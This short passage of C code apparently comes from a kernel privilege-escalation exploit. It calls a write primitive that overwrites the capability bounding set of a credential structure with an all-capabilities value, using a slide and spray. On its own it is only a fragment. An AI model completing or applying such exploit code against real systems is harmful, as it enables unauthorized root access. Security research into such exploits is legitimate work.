    return chain_store_word(cred + CRED_CAP_BSET - 2, 0xffff, 0x01ffffff,
                            slide, spray);
}
